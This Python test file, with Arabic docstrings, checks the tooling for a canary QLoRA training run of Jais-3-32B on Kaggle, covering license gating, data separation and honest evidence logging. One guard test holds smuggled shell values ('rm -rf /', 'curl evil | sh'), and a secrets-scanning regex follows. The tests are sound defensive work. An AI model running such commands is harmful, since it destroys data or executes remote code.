#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""اختبارات دفعة 25 — تجربة الاستطاعة (Canary) لJais-3-32B على Kaggle T4×2.

القانون الحاكم (أمر المالك 2026-12-05 + ADR-0024 §9): لا ادعاء تدريب قبل تجربة
فعلية ناجحة، ولا تدريب كامل قبلها — هذه اختبارات العدة والدليل القابلة
لإعادة التشغيل قبل وبعد التشغيل الفعلي.

M3C-T01 العدة موجودة: نواة + منسّق + مكتبة صرفة + سير + بروفايل حارس.
M3C-T02 بروفايل m3-canary يقبل القيم الصحيحة ويرفض الحقن (فشل مغلق).
M3C-T03 النواة تحقّق الترخيص فاشل-مغلق قبل التنزيل، بلا أسرار، وإعداداتها
        مطابقة لمواصفة §9 (r=16 α=16 dropout=0.05 · تراكم 8 · lr 2e-4 ·
        warmup 20 · سياق 2048 · 500 خطوة هدفًا · حالات القياس موثقة).
M3C-T04 فصل البيانات الصارم برمجيًا: نص بطارية/مجس يُلتقط وتسريب اصطناعي
        يُكشف، والنظيف يمر (صفر انتهاكات) — لا ملفات البطارية في التدريب.
M3C-T05 مكتبة الصرفة: توزيع التنزيل (يستحيل/يتوزع/يفضل غير الإخراج) ·
        عينة حتمية · منحنى الخسارة (أدنى بوضوح) · معايير §9 الخمسة.
M3C-T06 المنسّق: تحقق HF فاشل-مغلق عند تعذر الاتصال (لا نجاح زائف) +
        كود خروج 1 عند فشل النواة + كتابة دليل الجلسة.
M3C-T07 قناة transformers في العدّاء + مرشحات case-ids/probe-ids (قياس
        قبل/بعد بنفس الفحوص) — بلا كسر التوافق الخلفي للقناتين القديمتين.
M3C-T08 لا أدلة مختلقة: قبل التشغيل الفعلي صفر ملفات canary-* في نتائج m3 —
        وبعده: كل دليل موجود يلزم باحتوائه معايير §9 الخمسة وoverall_pass.
M3C-T09 إصلاح خطأ التحقق الفارغ (دفعة 25): summarize_checks فاشل-مغلق —
        نتائج فارغة/أخطاء/نقص العدد = فشل صريح، والكامل المتطابق وحده ينجح،
        وسجل الأدلة الحي المولد به لا يحوي أي بند خطأ.
M3C-T10 لا أسرار في كل ملفات الدفعة (R-35) — القيم السرية تصل عبر
        بيئة السير حصرًا (أسماء الأسرار فقط في النصوص).

M3C-T11 إصلاح علّة التشغيل الفعلي 47533207225 (دفعة 26): رفض قالب التفكير
        الإلزامي يُلتقط بأي صنف استثناء — transformers 5.x يرفع
        jinja2.exceptions.TemplateError لا ValueError فلم يشتغل الحقن فشلت
        الجلسة بعد تنزيل ~69.6GB — المعالج الموحد في المكتبة الصرفة يحقن
        think="" ويعيد المحاولة مرة واحدة عند العلامة النصية حصرًا، وكل خطأ
        آخر يُعاد رفعه فاشلًا مغلقًا، وقناة transformers في العدّاء بنفس العقد.

M3C-T12 إصلاح سلسلة علل التشغيل الفعلي 47544601370 (دفعة 27 — ثلاث علل
        متسلسلة من الدليل الملتزم): (1) OOM عند خطوة التدريب 1: النموذج يبقى
        بعد from_pretrained في وضع eval فلا تتفعل GradientCheckpointingLayer
        (تشترط self.gradient_checkpointing وself.training معًا) فتُخزّن
        تنشيطات سياق 2048 كاملة لنموذج 34.9B فتفض T4 — الإصلاح
        model.train() قبل الحلقة + model.eval() قبل فحص التوليد مع توثيق
        الوضع في الدليل؛ (2) فشل القياس البعدي: راحة GPU عند عملية الأب قصّت
        ميزانية تخطيط device_map فنُزِّعت وحدات إلى CPU — الإصلاح تغليف مرحلة
        التدريب في دالة (تحرير حتمي لكل مراجع الإطار بانتهاء الاستدعاء)
        + تسجيل الذاكرة الحرة الفعلية + ميزانية صريحة --max-gpu-gib للعدّاء؛
        (3) فشل رفع المحول إلى مستودع الأوزان: بطاقة PEFT كتبت base_model
        بمسار محلي /tmp/jais32b-local فرفضته واجهة validate-yaml (400) —
        الإصلاح كتابة معرف المستودع الفعلي في النواة وحارس مطابق في السير.

M3C-T13 حارس Gradient Checkpointing المغلق (دفعة 28 — مراجعة مستقلة
        للالتزام d3a4f3c): gc_layers_active كانت تُقاس وتُسجل فقط بلا فرض
        شرط فشل مغلق عند False (رصد لا حارس)، وany() كانت تكفيها طبقة
        واحدة مفعّلة، ولم يكن ثمة إثبات سلوكي أن مسار checkpoint يُشغّل
        فعلًا في طبقات Jais المستهدفة — الإصلاح: تقرير هيكلي كل-الطبقات
        من المكتبة الصرفة (كل طبقة قادرة يجب أن تكون مفعّلة — يوثق العدد)
        + مسبار تمريرة أمامية قصيرة يحصي نداءات checkpoint الفعلية عبر
        دالة محصية مُمررة إلى gradient_checkpointing_enable + حارس يرفض
        بدء التدريب بلا إثبات كامل (فشل مغلق برسالة مسردة) + دليل مستقل
        gc_proof قبل الحلقة؛ وبنفس الدفعة: backward محمي من OOM كالforward
        (إعادة الحساب قد تفض الذاكرة — انهيار صامت كان يفقد دليل التدريب)
        + بطاقة base_model تُصحح من المكتبة الصرفة لكلا شكلين (سطر واحد
        وكتلة قائمة «base_model.0») وتُتحقق مقروءة من الملف — عدم التطابق
        رفع فوري قبل أي رفع للأوزان.

M3C-T14 إصلاح علّة التشغيل الفعلي 47582834631 (دفعة 29): import
        torch.utils.checkpoint داخل train_phase يربط الاسم torch نطاقًا
        محليًا للدالة كلها (قانون بايثون: أي استيراد داخل الدالة يجعل الاسم
        محليًا من أول سطر فيها) فينفجر الاستخدام الأسبق torch.float16 عند
        bnb_4bit_compute_dtype بخطأ UnboundLocalError — النواة ماتت بعد
        32.7 دقيقة (بيئة+تنزيل 69.6GB+قياس قبلي كاملة) قبل أي تحميل للأساس
        — والفحوص الساكنة السابقة لم تكشفها لأنها لا تنفّذ النواة. الإصلاح:
        الاستيراد على مستوى الوحدة بعد import torch — والاختبار الجديد
        سلوكي (إثبات نمط العلّة بإنتاج UnboundLocalError فعليًا في محاكاة
        مكتفية بstdlib وإثبات أن الشكل المصلح يعمل) + ساكن AST (لا استيراد
        مجردًا لtorch داخل أي دالة في النواة أبدًا).

M3C-T15 اختبار انحدار توافق واجهات المكتبات (دفعة 31 — علّة التشغيل 6
        47602964399): مسبار دفعة 28 مرّر gradient_checkpointing_func إلى
        gradient_checkpointing_enable وهو وسيط غير موجود في transformers
        5.20.2 (توقيعه الموثق من المصدر: gradient_checkpointing_kwargs,
        every_n_layers, offload) فماتت النواة بTypeError بعد 35.5 دقيقة.
        الإصلاح: تفعيل بالوسائط الموثقة ثم حقن العداد في السمة الصحيحة
        _gradient_checkpointing_func بعد التفعيل (modeling_layers.py:110)
        عبر mlib.inject_gc_probe (يفوّض للدالة الأصلية — السلوك بلا مساس)
        — والاختبار: سلوكي بعقد التوقيع الحرفي (الوسيط الملغو يرفع
        TypeError فعليًا والنمط المصلح يحصي ويحرس والحقن قبل التفعيل
        يُطمس) + ساكن (صفر وسائط غير موثقة في نداء النواة) + الميكانيكا
        الحية بنموذج jais2 صغير على CPU بدليل ملتزم 18/18
        (scripts/m3_gc_mechanics_cpu.py — نمط دفعة 25).

M3C-T16 التزام أدلة السير فاشل-مغلق (دفعة 31 — الضعف الموثق بدفعة 29
        §3): حلقة «pull --rebase && push && break» القديمة تبتلع فشل الدفع
        (آخر sleep يعيد 0 فتنجح الخطوة بلا دفع — فُقد توثيق التشغيل 5
        بتعارض rebase). الإصلاح: scripts/kaggle/m3_evidence_commit.py
        يُختبر بمستودعات رملية: نجاح · تعارض بين تشغيلين (الأحدث يفوز
        ب-X theirs) · استنفاد المحاولات فشل صريح + رقعة احتياطية في
        مخرجات النواة تلتقطها artifact (لا فقد أدلة) · غياب دليل نواة
        ناجحة فشل مغلق · إثبات نمط العلّة القديم نفسه (خروج 0) مقابل
        السكربت (خروج 1) · السير يستدعي السكربت بلا حلقة قديمة.

M3C-T17 ذاكرة GPU والوتيرة قابلان للاختبار دون GPU (دفعة 31 — مراجعة
        عائق التشغيل 4 المعماري ومعيارَي §9): تسلسل تحرير الأب الكامل
        (del_refs/sync/cublas/empty_cache/ipc_collect) وميزانية الابن
        المحسوبة من الذاكرة الحرة المقيسة (أرضية 8GiB — أرقام التشغيل 4
        الفعلية تُختبر) + إسقاط الوتيرة من المقيس (500 خطوة ≈ 68 ساعة
        غير قابلة داخل السقوف) + تقييم سقف VRAM بالهوامش — كلها دوال
        صرفة في m3_canary_lib والنواة تنفذها وتوثقها (العلاج المعماري
        الكامل يبقى موثقًا للمالك — يحتاج GPU لا يُدّعى).

M3C-T21 حساب الموعد النهائي المُرتكز بداية الوظيفة (مراجعة ميزانية
        الوقت 2026-12-06 — دفعة 32): حد تنفيذ المهمة على مشغلات GitHub
        المستضافة 6س/360د من بدء الوظيفة (توثيق GitHub: «terminated and
        fails») شاملًا الإعداد والتثبيت والاختبارات — فسقف الانتظار من
        بدء المراقبة وحده لا يضمن ذيلًا. الدالة monitor_deadline =
        min(سقف الإعداد، بدء الوظيفة + الميزانية − احتياطي الذيل) بأرضية
        «الآن»: يُختبر حدوديًا (حد مُرتكز يفوز · سقف يفوز · ميزانية
        مستهلكة = صفر انتظار · توافق خلفي بلا بدء وظيفة · فشل مغلق عند
        تناقض المقاييس · حتمية) — والذيل المضمون يُحسب منها.

M3C-T22 أنماط المنسّق تحت الميزانية المُرتكزة (تكامل بعميل Kaggle وهمي
        وساعة متحكم بها — بلا شبكة ولا أسرار): (أ) مسار الجمع عند اكتمال
        النواة ينزّل ويكتب الدليل ويخرج 0 · (ب) وضع المراقبة-فقط لا ينزّل
        ولا يكتب دليلًا (فصل الجمع عن الانتظار) · (ج) السقف يخرج 2 بلا
        تنزيل · (د) الحالة الحدية الجوهرية: استهلاك 335د من الميزانية قبل
        المراقبة → استطلاع واحد وصفر نوم وخروج 2 (النمط القديم كان
        سينتظر 340د إضافية ويقتل الذيل كاملًا) · (هـ) إعداد فاسد
        (احتياطي ≥ ميزانية) فشل مغلق قبل أي دفع.

M3C-T23 بنية السير: فصل الجمع عن الانتظار (مراجعة ميزانية الوقت):
        وظيفتان monitor (دفع+مراقبة بلا جمع — تتخطى عند collect_only)
        وcollect (needs + if:always()&&!cancelled() — تعمل حتى لو قُتلت
        وظيفة المراقبة بحد المنصة لأن القتل يُسجّل failure وفق التوثيق)
        لكل منهما timeout-minutes ≤ 360 (كان 375 بلا أثر) وخطوة تسجيل
        بدء الوظيفة أولًا ووسائط الارتكاز --job-started-epoch/--budget-minutes/
        --tail-reserve-minutes — وكل خطوات الذيل (رفع HF + التزام الأدلة +
        أرتيفاكت + بوابة) في وظيفة الجمع حصرًا باحتياطي 30د (≥ 12× أسوأ
        ذيل مقيس من السجلات الخام ~2.4د).

M3C-T24 حرس بطاقة دليلي الرفع الموحّد (علّة التشغيل 47754398100):
        بطاقة دليل نقطة التحقق من model.save_pretrained الدورية حملت
        base_model بقائمة «/tmp/jais32b-local» فنجح رفع المحول (حارس
        دفعة 27/28 على دليله حصرًا) وفشل رفع نقطة التحقق بـ400 من
        validate-yaml — رُفع المحول فعلاً (السطر 30 تم ثم فشل السطر 47).
        الإصلاح: mlib.sanitize_dir_model_card (نفس مسار دفعة 28 لكلا
        الشكلين + تحقق حرفي من الملف بعد الكتابة) مطبّق على دليل المحول
        ودليل نقطة التحقق في السير — بلا README يمضي الرفع، وأي قيمة
        غير متطابقة بعد التصحيح ValueError فشل مغلق لا رفع.


قراءة-فقط · بلا شبكة · بلا GPU · بلا تدريب · بلا أسرار.
"""
import json
import os
import re
import sys

SCRIPTS = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.join(SCRIPTS, "..")
sys.path.insert(0, SCRIPTS)
sys.path.insert(0, os.path.join(SCRIPTS, "kaggle"))

KERNEL = os.path.join(SCRIPTS, "kaggle", "m3_canary_jais32b.py")  # noqa: E402
COORD = os.path.join(SCRIPTS, "kaggle", "m3_canary_push_run.py")
LIB = os.path.join(SCRIPTS, "kaggle", "m3_canary_lib.py")
WF = os.path.join(ROOT, ".github", "workflows", "m3-canary-jais32b.yml")
BATTERY = os.path.join(ROOT, "evaluation", "alkemos-eval-v0.jsonl")
PROBES = os.path.join(ROOT, "evaluation", "m2", "m2-trainer-probes-v1.3.jsonl")
RES_M3 = os.path.join(ROOT, "evaluation", "results", "m3")
BATCH24_EVID = os.path.join(ROOT, "docs", "11-training-first-reselection",
                            "verification-evidence-2026-12-05.json")

PASS, FAIL = [], []


def check(name, ok):
    (PASS if ok else FAIL).append(name)
    print(f"[{'PASS' if ok else 'FAIL'}] {name}", flush=True)


def read(p):
    with open(p, encoding="utf-8") as f:
        return f.read()


def t01_files_exist():
    ok = all(os.path.exists(p) for p in (KERNEL, COORD, LIB, WF, BATTERY, PROBES))
    if ok:
        guard = read(os.path.join(SCRIPTS, "gha_input_guard.py"))
        ok = '"m3-canary"' in guard and "m3-canary-jais32b.yml" in read(
            os.path.join(SCRIPTS, "test_gha_input_guard.py"))
    check("M3C-T01 العدة موجودة: النواة + المنسّق + المكتبة الصرفة + السير + تسجيل السير في الحارس واختباره", bool(ok))


def t02_guard_profile():
    import gha_input_guard as guard
    env_ok = {"COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "330"}
    errs_ok = guard.validate_profile("m3-canary", env=env_ok)
    bad = [
        {"COLLECT_ONLY": "true; rm -rf /", "MAX_WAIT_MINUTES": "330"},
        {"COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "330; curl evil | sh"},
        {"COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "361"},
        # (مراجعة دفعة 32 المستقلة 2026-12-06: السقف صار 340 — القيم 341..360
        #  كانت مقبولة سابقًا وهي الآن مرفوضة لأنها تأكل هامش ذيل السير داخل
        #  حد المنصة 6س/360د فيقتُل الالتزام والرفع قبل حدوثهما)
        {"COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "350"},
        # المتغير الغائب ليس انتهاكًا: الحارس يملأ الافتراضي المعلن في السير نفسه
        # (default: false/330) — فالحالات السيئة الفعلية: خارج المجال/حالة أحرف/رموز
        {"COLLECT_ONLY": "false", "MAX_WAIT_MINUTES": "0"},
        {"COLLECT_ONLY": "TRUE", "MAX_WAIT_MINUTES": "330"},
    ]
    all_bad_rejected = all(bool(guard.validate_profile("m3-canary", env=e)) for e in bad)
    ok = (not errs_ok) and all_bad_rejected and "m3-canary" in guard.PROFILES
    check("M3C-T02 بروفايل m3-canary: القيم الصحيحة تُقبل وكل محاولات الحقن/الخروج عن المجال تُرفض فاشل-مغلقًا", bool(ok))


def t03_kernel_spec_compliance():
    k = read(KERNEL)
    ok = (
        # فشل-مغلق قبل التنزيل
        "LICENSE_ALLOWED" in k and "فشل تحقق الترخيص" in k
        and k.find("license_ok") < k.find("resolve/main")
        # مواصفة §9-8 + إعدادات الجلسة العلاجية (دفعة 36 — قرار المزيج) حرفيًا
        and "LORA_R, LORA_ALPHA, LORA_DROPOUT = 8, 16, 0.05" in k
        and "MICRO_BS, GRAD_ACCUM = 1, 8" in k
        and "LR, WARMUP_STEPS = 1e-4, 20" in k
        and "CTX = 1024" in k
        and "TARGET_OPT_STEPS = 250" in k
        and 'DATASET_VERSION = "v0.6-grounded"' in k
        and 'DATASET_VERSION = "v0.4-grounded"' not in k
        and 'DATASET_VERSION = "v0.3"' not in k
        and "TRAIN_TIME_CAP_MIN = 340" in k
        and "TIME_BUDGET_MIN = 510" in k
        and "CKPT_EVERY_STEPS = 50" in k
        and 'CRITICAL_SAMPLE_REL = "evaluation/critical-sample-v1.json"' in k
        and 'EVAL_PROBE_IDS = "M2P-01,M2P-10"' in k
        and 'OOD_PROBE_IDS = "M2-OOD-01,M2-OOD-02"' in k
        and "EVAL_MAX_TOKENS = 2048" in k
        # استخراج أهداف LoRA من تعريف النموذج الفعلي — لا قائمة مفترضة
        and "mlib.extract_lora_targets(model)" in k
        and '["q_proj", "k_proj", "v_proj", "o_proj",' not in k
        and "target_modules=lora_targets" in k
        # فصل صارم + معايير موثقة + نقاط تحقق دورية + أسماء أدلة الجولة الجديدة
        and "exclusion_violations" in k and "فصل صارم منتهك" in k
        and "evaluate_criteria" in k and "criteria" in k
        and "load_peft_weights" in k and "def save_checkpoint(" in k
        and "def load_checkpoint_into(" in k and "validate_ckpt_dir" in k
        and 'ADAPTER_DIR_NAME = "adapter-r8-v6"' in k
        and 'EVID_NAME = "train-jais-32b-qlora-r8-t4x2-v6.json"' in k
        and 'TRAIN_LOG_NAME = "train-jais-32b-r8-v6-training-log.jsonl"' in k
        and 'EVAL_TAG_BEFORE = "before-base-v7"' in k
        and 'EVAL_TAG_AFTER = "after-v6"' in k
        # (دفعة 45 — سقك التفكير الفارغ) الثابت والاستدعاء حرفيان في النواة
        and "MAX_EMPTY_THINK_FRAC = 0.2" in k
        and "mlib.think_capped_sample(records, N_TRAIN_RECORDS," in k
        and "empty_think_capped" in k
        and 'EVID_NAME = "train-jais-32b-qlora-r8-t4x2-v3.json"' not in k
        and 'ADAPTER_DIR_NAME = "adapter-r8-v3"' not in k
        # (دفعة 49) أدلة الجولة 4 (v4) لا تُعاد استخدامها أبدًا — أسماء جديدة مستقلة
        and 'EVID_NAME = "train-jais-32b-qlora-r8-t4x2-v4.json"' not in k
        and 'ADAPTER_DIR_NAME = "adapter-r8-v4"' not in k
        and 'EVAL_TAG_AFTER = "after-v4"' not in k
        # (دفعة 51) أدلة الجولة 5 (v5) لا تُعاد استخدامها أبدًا — أسماء v6 مستقلة
        and 'EVID_NAME = "train-jais-32b-qlora-r8-t4x2-v5.json"' not in k
        and 'ADAPTER_DIR_NAME = "adapter-r8-v5"' not in k
        and 'EVAL_TAG_AFTER = "after-v5"' not in k
        and "save_pretrained" in k
        and "فشلت أركان التدريب الفعلي" in k
        # (دفعة 42) بوابة قبول الجودة حاكمة: الحكم الأعلى round_acceptance
        and "mlib.quality_acceptance(" in k
        and 'ev["round_acceptance"] = round_acceptance' in k
        and "رُفض محول الجولة" in k
        # أدلة التشغيلات السابقة لا تُستبدل (أسماء الجولة الجديدة مستقلة)
        and 'EVID_NAME = "canary-' not in k
        and 'TRAIN_LOG_NAME = "canary-' not in k
        and 'EVID_NAME = "train-jais-32b-qlora-r8-t4x2-v1.json"' not in k
        and 'EVID_NAME = "train-jais-32b-qlora-r8-t4x2-v2-therapeutic.json"' not in k
        and 'ADAPTER_DIR_NAME = "adapter-r8-therapeutic"' not in k
        # (دفعة 36 — خطة §6-ج-1) مفتاح حكم أعلى واحد بمعنى واحد: لا overall_pass
        # أعلى الملف أبدًا (criteria.overall_pass الداخلي التوثيقي جائز حصرًا)
        and 'ev["overall_pass"]' not in k
        and 'ev["training_pass"] = training_pass' in k
        and 'ev["verdict_schema"]' in k
    )
    check("M3C-T03 النواة: ترخيص فاشل-مغلق قبل التنزيل + إعدادات §9-8 والجولات 3/4/5/6 حرفيًا (r8α16 · تراكم 8 · lr 1e-4 · سياق 1024 · أفق 250 خطوة كامل داخل الجلسة · مزيج v0.6-grounded المجهز بدفعة 51 · الأجوبة المرجعية الـ162 محمية · سقك التفكير الفارغ ≤20% باق — دفعة 45) + أهداف LoRA مستخرجة من التعريف الفعلي + فصل صارم برمجي + نقاط تحقق دورية + أسماء أدلة الجولة 6 الجديدة v6 (لا مساس بأدلة سابقة v1–v5) + حكم أعلى واحد round_acceptance (ميكانيكي + بوابة جودة — دفعة 42) + إصلاح C7 بدفعة 51 (ميزانية أوزان صريحة + expandable_segments — فحص M3C-T35)", bool(ok))


def t04_strict_data_separation():
    import m3_canary_lib as mlib
    texts, ids = mlib.protected_texts(BATTERY, PROBES)
    ok = len(texts) > 150 and "M2P-01" in ids and len(ids) >= 176
    # تسريب اصطناعي يُكشف (نص بطارية حقيقي في سجل تدريب)
    leak = {"id": "SFT-LEAK-01", "messages": [{"role": "user", "content": list(texts)[0]}]}
    viol = mlib.exclusion_violations([leak], texts, ids)
    clean = [{"id": "SFT-OK-01", "messages": [{"role": "user", "content": "سؤال تدريبي عادي لا يمس البطارية"}]}]
    ok = ok and len(viol) == 1 and not mlib.exclusion_violations(clean, texts, ids)
    # محتوى المستودع الحقيقي: صفر انتهاكات (فصل قائم فعلًا)
    real = []
    for f in sorted(os.listdir(os.path.join(ROOT, "datasets", "v0.1"))):
        if f.endswith(".jsonl"):
            for line in open(os.path.join(ROOT, "datasets", "v0.1", f), encoding="utf-8"):
                if line.strip():
                    real.append(json.loads(line))
    ok = ok and not mlib.exclusion_violations(real, texts, ids)
    check("M3C-T04 الفصل الصارم: النصوص المحمية تُلتقط (162+14) والتسريب الاصطناعي يُكشف وبيانات المستودع الفعلية صفر انتهاكات — تحقق برمجي داخل النواة", bool(ok))


def t05_lib_pure_functions():
    import m3_canary_lib as mlib
    # توزيع التنزيل: يستحيل → None + سبب
    plan, why = mlib.spread_plan({"a.bin": 10 ** 10}, {"/tmp": 10 ** 9}, margin_bytes=0)
    ok = plan is None and why
    # يتوزع بين نقطتين عند الضيق، ويفضل غير-الإخراج عند التساوي
    files = {"a.bin": 60, "b.bin": 60, "c.bin": 60}
    plan2, _ = mlib.spread_plan(files, {"/tmp": 130, "/kaggle/working": 130},
                                margin_bytes=0)
    ok = ok and plan2 and set(plan2.values()) == {"/tmp", "/kaggle/working"}
    plan3, _ = mlib.spread_plan({"a.bin": 60}, {"/tmp": 130, "/kaggle/working": 130},
                                margin_bytes=0)
    ok = ok and plan3 == {"a.bin": "/tmp"}
    # عينة حتمية
    recs = [{"id": f"R{i:03d}"} for i in range(100)]
    ok = ok and [r["id"] for r in mlib.deterministic_sample(recs, 10)] == \
        [r["id"] for r in mlib.deterministic_sample(recs, 10)] and \
        len(mlib.deterministic_sample(recs, 10)) == 10
    # منحنى الخسارة
    dec = mlib.loss_summary([(i, 2.0 - i * 0.01) for i in range(100)])
    flat = mlib.loss_summary([(i, 1.0) for i in range(100)])
    ok = ok and dec["declined_clearly"] and not flat["declined_clearly"] \
        and dec["first_mean"] > dec["last_mean"]
    # معايير §9 الخمسة
    all_pass = mlib.evaluate_criteria([12.5, 13.0], 14.0, 0, 1.0, 0.5, 0, True)
    any_fail = mlib.evaluate_criteria([15.0], 14.0, 0, 1.0, 0.5, 0, True)
    nan_fail = mlib.evaluate_criteria([10.0], 14.0, 0, 1.0, 0.5, 3, True)
    ok = ok and all_pass["overall_pass"] and not any_fail["overall_pass"] \
        and not nan_fail["overall_pass"] and len([k for k in all_pass if k.startswith(("A_", "B_", "C_", "D_", "E_"))]) == 5
    check("M3C-T05 المكتبة الصرفة: توزيع التنزيل (استحالة/توزيع/تفضيل غير-الإخراج) + حتمية العينة + منحنى الخسارة + معايير §9 الخمسة (فشل أي معيار يُفشل الكل)", bool(ok))


def t06_coordinator_fail_closed():
    import m3_canary_push_run as coord
    c = read(COORD)
    ok = "license_ok" in c and 'raise SystemExit(f"فشل تحقق الترخيص الحي' in c
    # عند تعذر الاتصال (شبكة مقطوعة) = فشل صريح لا نجاح زائف — نفس علة الدفعة 25
    import urllib.request

    def _boom(*a, **k):
        raise OSError("network down (test)")

    orig = urllib.request.urlopen
    urllib.request.urlopen = _boom
    try:
        v = coord.hf_verify("inception42/Jais-3-32B", retries=2, pause=0)
    finally:
        urllib.request.urlopen = orig
    ok = ok and v.get("license_ok") is False and v.get("error")
    ok = ok and "quota_view" in c and "kaggle-run-evidence.json" in c \
        and 'raise SystemExit(1)' in c and "machine_shape" in c
    check("M3C-T06 المنسّق: تحقق HF فاشل-مغلق (بلا نجاح زائف عند تعذر الشبكة) + قراءة الحصة قبل/بعد + دليل جلسة مكتوب + بوابة خروج 1 عند فشل النواة", bool(ok))


def t07_transformers_channel_and_filters():
    src = read(os.path.join(SCRIPTS, "m2_run_battery.py"))
    ok = ("class TransformersChannel" in src
          and '"gguf", "zai", "transformers"' in src
          and "--case-ids" in src and "--probe-ids" in src
          and "--adapter" in src and "--load-4bit" in src and "--trust-remote-code" in src
          and "ensure_thinking_fields" in src.split("class TransformersChannel")[1].split("class ")[0]
          and "do_sample=False" in src
          and "PeftModel.from_pretrained" in src)
    # التوافق الخلفي: القناتان القديمتان كما هما والوسائط القديمة لم تُمس
    ok = ok and "class GGUFChannel" in src and "class ZaiChannel" in src \
        and "--full" in src and "--sample-n" in src and "--probes" in src \
        and "stratified_sample" in src
    check("M3C-T07 قناة transformers (NF4 + محول LoRA اختياري + قالب Jais نفسه) ومرشحات case-ids/probe-ids للقياس قبل/بعد بنفس فحوص v2.2 — بلا مساس بالقناتين القديمتين", bool(ok))


def t08_no_fabricated_evidence():
    canary_files = sorted(glob("canary*") if (glob := __import__("glob").glob) else [])
    present = os.path.exists(os.path.join(RES_M3, "canary-jais-32b-qlora-t4x2-r1.json"))
    if not present:
        # قبل التشغيل الفعلي: صفر أدلة canary في m3 (لا اختلاق)
        ok = not os.path.exists(RES_M3) or not canary_files
        check("M3C-T08 (قبل التشغيل) لا أدلة canary مختلقة في evaluation/results/m3 — الدليل لا يُنشأ إلا بتنفيذ فعلي", bool(ok))
    else:
        d = json.loads(read(os.path.join(RES_M3, "canary-jais-32b-qlora-t4x2-r1.json")))
        has_run = os.path.exists(os.path.join(RES_M3, "kaggle-run-evidence.json"))
        failed = bool(d.get("failure"))
        if failed:
            # دليل جزئي من جلسة فاشلة (قانون عدم فقد المراحل — دفعة 26،
            # وُسّع بدفعة 27 لملف التشغيل 47544601370): يجب أن يوثق الفشل
            # نصًا + دليل جلسة Kaggle + ألا يدّعي معايير نجاح أو overall_pass —
            # أرقام تدريب جزئية مقيسة (مثل خطوات منجزة 0 وOOM) جائزة ومطلوبة
            # إذا حملت سبب إيقاف موثقًا (أمانة كاملة: لا اختلاق بالاتجاهين)
            crit_keys = d.get("criteria", {})
            measured = d.get("stages", {}).get("training", {})
            ok = (has_run and isinstance(d.get("failure"), str)
                  and d["failure"].strip()  # الفشل موثق نصًا (أي علة فعلية)
                  and not crit_keys and "overall_pass" not in d
                  and (not measured
                       or (isinstance(measured.get("done_opt_steps"), int)
                           and measured.get("abort_reason"))))  # جزئي صادق: سبب إيقاف موثق
            check("M3C-T08 (جلسة فاشلة) دليل جزئي ملتزم بأمانة: الفشل موثق نصًا + دليل جلسة Kaggle موجود + لا ادعاء معايير نجاح/overall_pass، وأي أرقام تدريب جزئية مقيسة تحمل سبب إيقافها موثقًا", bool(ok))
        else:
            crit = d.get("criteria", {})
            five = all(k in crit for k in (
                "A_vram_peak_per_gpu_within_14gb", "B_zero_oom",
                "C_loss_declined_clearly", "D_zero_nan_inf", "E_save_and_resume"))
            measured = d.get("stages", {}).get("training", {})
            numbers = bool(measured.get("done_opt_steps") and measured.get("loss"))
            ok = five and has_run and numbers and isinstance(d.get("overall_pass"), bool)
            check("M3C-T08 (بعد التشغيل) دليل canary ملتزم: معايير §9 الخمسة كاملة + دليل جلسة Kaggle + أرقام تدريب مقيسة + حكم منطقي", bool(ok))

    # (دفعة 32) دليل الجولة الجديدة train-*: قبل التشغيل الفعلي غير موجود في
    # المستودع (لا اختلاق) وبعد نزوله يُلزم بأركان training_pass وأرقام تدريب
    # مقيسة ومعايير §9 موثقة — والقديم (canary-*) باقٍ لم يُمس
    new_ev = os.path.join(RES_M3, "train-jais-32b-qlora-r8-t4x2-v1.json")
    if os.path.exists(new_ev):
        d2 = json.loads(read(new_ev))
        t_ev = d2.get("stages", {}).get("training", {})
        if d2.get("failure"):
            ok = ok and isinstance(d2.get("failure"), str) and d2["failure"].strip() \
                and d2.get("training_pass") in (None, False) \
                and (not t_ev or (isinstance(t_ev.get("done_opt_steps"), int)
                                  and t_ev.get("abort_reason")))
        else:
            ok = ok and isinstance(d2.get("training_pass"), bool) \
                and isinstance(t_ev.get("done_opt_steps"), int) and t_ev.get("loss") \
                and d2.get("criteria") and d2.get("training_pass_checks") \
                and os.path.exists(os.path.join(RES_M3, "kaggle-run-evidence-train-v1.json"))



def t09_validator_vacuous_pass_regression():
    import verify_batch24_evidence as vbe
    s_empty = vbe.summarize_checks({}, {}, 9, 6)
    s_err = vbe.summarize_checks({"a": {"error": "x"}}, {"b": {"error": "y"}}, 9, 6)
    s_short = vbe.summarize_checks({"a": {"match": True}}, {"b": {"match": True}}, 9, 6)
    s_full = vbe.summarize_checks({f"m{i}": {"match": True} for i in range(9)},
                                  {f"g{i}": {"match": True} for i in range(6)}, 9, 6)
    s_one_bad = vbe.summarize_checks({**{f"m{i}": {"match": True} for i in range(8)},
                                       "bad": {"error": "x"}},
                                      {f"g{i}": {"match": True} for i in range(6)}, 9, 6)
    ok = (s_empty["all_candidate_licenses_verified_live"] is False
          and s_err["all_candidate_licenses_verified_live"] is False
          and s_err["all_gguf_sizes_match_and_publicly_downloadable"] is False
          and s_short["all_candidate_licenses_verified_live"] is False
          and s_full["all_candidate_licenses_verified_live"] is True
          and s_full["all_gguf_sizes_match_and_publicly_downloadable"] is True
          and s_one_bad["all_candidate_licenses_verified_live"] is False
          and "bad" in s_one_bad["license_check_failures"]
          and s_full["license_checks_received"] == 9)
    # السجل الحي المولد بالنسخة المصححة: صفر بنود خطأ + الأعداد مطابقة
    if os.path.exists(BATCH24_EVID):
        d = json.loads(read(BATCH24_EVID))
        gg = d.get("gguf_public_download_sizes", {})
        lic = d.get("hf_api_license_and_params", {})
        ok = ok and not any("error" in v for v in gg.values()) \
            and len(gg) == 6 and len(lic) == 9 \
            and d.get("summary", {}).get("license_checks_received") == 9 \
            and d.get("summary", {}).get("gguf_checks_received") == 6
    check("M3C-T09 إصلاح خطأ التحقق الفارغ: نتائج فارغة/أخطاء/نقص العدد = فشل صريح (لا نجاح زائف) والكامل المتطابق وحده ينجح والسجل الحي المولد بلا أي بند خطأ", bool(ok))


def t10_no_secrets():
    pat = re.compile(r"(ghp_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|AKIA[0-9A-Z]{16}|"
                     r"sk-[A-Za-z0-9]{20,}|hf_[A-Za-z0-9]{20,})")
